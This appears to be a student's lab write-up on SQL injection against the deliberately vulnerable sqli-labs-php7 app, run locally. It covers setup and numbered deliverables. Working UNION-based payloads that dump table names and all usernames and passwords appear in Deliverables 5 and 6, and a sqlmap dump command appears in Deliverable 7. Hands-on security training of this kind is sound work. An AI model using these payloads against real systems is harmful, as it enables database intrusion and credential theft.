# Overview
We are going to be reviewing SQL Injection. 

***

## Preparation
```
sudo systemctl enable mysqld
sudo systemctl start mysqld
```

1. Log in to mysql without password -> `sudo mysql -u root`
2. Change Root Password -> `SET PASSWORD FOR 'root'@'localhost' = PASSWORD('mypass');`
3. `FLUSH PRIVILEGES;`

## Clone the sqli-labs-php git repo
```
cd ~/TechJournal-SEC335/week9
git clone https://github.com/skyblueee/sqli-labs-php7.git
cd sqli-labs-php7
```
1. Edit sql-connections/db-creds.inc -> Change password

## Start the Application
1. `php -S 127.0.0.1:8090 -t .`
2. <img width="733" height="361" alt="Screenshot 2026-04-20 at 9 22 37 PM" src="https://github.com/user-attachments/assets/40a93a6f-c043-49c5-b614-891c97a70d9c" /><br>
3. `Setup/reset Database for labs`
4. <img width="750" height="583" alt="Screenshot 2026-04-20 at 9 23 29 PM" src="https://github.com/user-attachments/assets/25d0c70d-a513-4357-b34e-5a8bd5436bc7" /><br>
5. Edit to add more error handing -> `sudo nano Less-1/index.php`<br>
<img width="721" height="654" alt="image" src="https://github.com/user-attachments/assets/f7b3806b-9ba0-4bdd-92f5-b5e9cdaa0a6f" /><br>

# Activities
## Deliverable 1: Display the Login name and password for arbitrary user
<img width="1080" height="333" alt="Screenshot 2026-04-20 at 9 40 12 PM" src="https://github.com/user-attachments/assets/2b9c40c4-a5ae-47b2-938e-08e795d812c5" /><br>

## Deliverable 2: Error condition when number of columns are exceeded

<img width="1151" height="321" alt="Screenshot 2026-04-20 at 9 48 29 PM" src="https://github.com/user-attachments/assets/8bd05382-d3ec-4241-ae2e-5710614c6c37" />

## Deliverable 3: A Union select that displays your own value for login name and password
<img width="1092" height="335" alt="Screenshot 2026-04-20 at 9 54 51 PM" src="https://github.com/user-attachments/assets/57811bc9-21b0-42a4-8705-9a7df83837eb" />

## Deliverable 4: Another union that displays the mysql user and database
<img width="1152" height="450" alt="Screenshot 2026-04-20 at 9 57 07 PM" src="https://github.com/user-attachments/assets/9634c6cd-1643-4f95-9a6c-6d8015fca050" />

## Deliverable 5: Union that dumps all the tables in the current database
```
127.0.0.1:8090/Less-1?id=-1' UNION all SELECT 1,GROUP_CONCAT(table_name, '<br>'),3 FROM information_schema.columns WHERE table_schema='security'--+
raw_sql: SELECT * FROM users WHERE id='-1' UNION all SELECT 1,GROUP_CONCAT(table_name, '<br>'),3 FROM information_schema.columns WHERE table_schema='security'-- ' LIMIT 0,1
```

## Deliverable 6: Union that dumps all the usernames and passwords
```
127.0.0.1:8090/Less-1?id=-1' UNION all SELECT 1,GROUP_CONCAT(username, '<br>'),GROUP_CONCAT(password, '<br>') FROM users--+
raw_sql: SELECT * FROM users WHERE id='-1' UNION all SELECT 1,GROUP_CONCAT(username, '<br>'),GROUP_CONCAT(password, '<br>') FROM users-- ' LIMIT 0,1
```

<img width="1133" height="790" alt="Screenshot 2026-04-20 at 10 03 40 PM" src="https://github.com/user-attachments/assets/00528dcf-7271-4a59-a34a-688266d6f731" />

## Deliverable 7: Sqlmap
`sqlmap -u "http://127.0.0.1:8090/Less-1?id=1" --level=3 --risk=2 -D security -T users -dump`

<img width="743" height="567" alt="Screenshot 2026-04-20 at 10 08 20 PM" src="https://github.com/user-attachments/assets/1ca2e4b1-2bd8-48c1-8157-651c1f5a7505" />



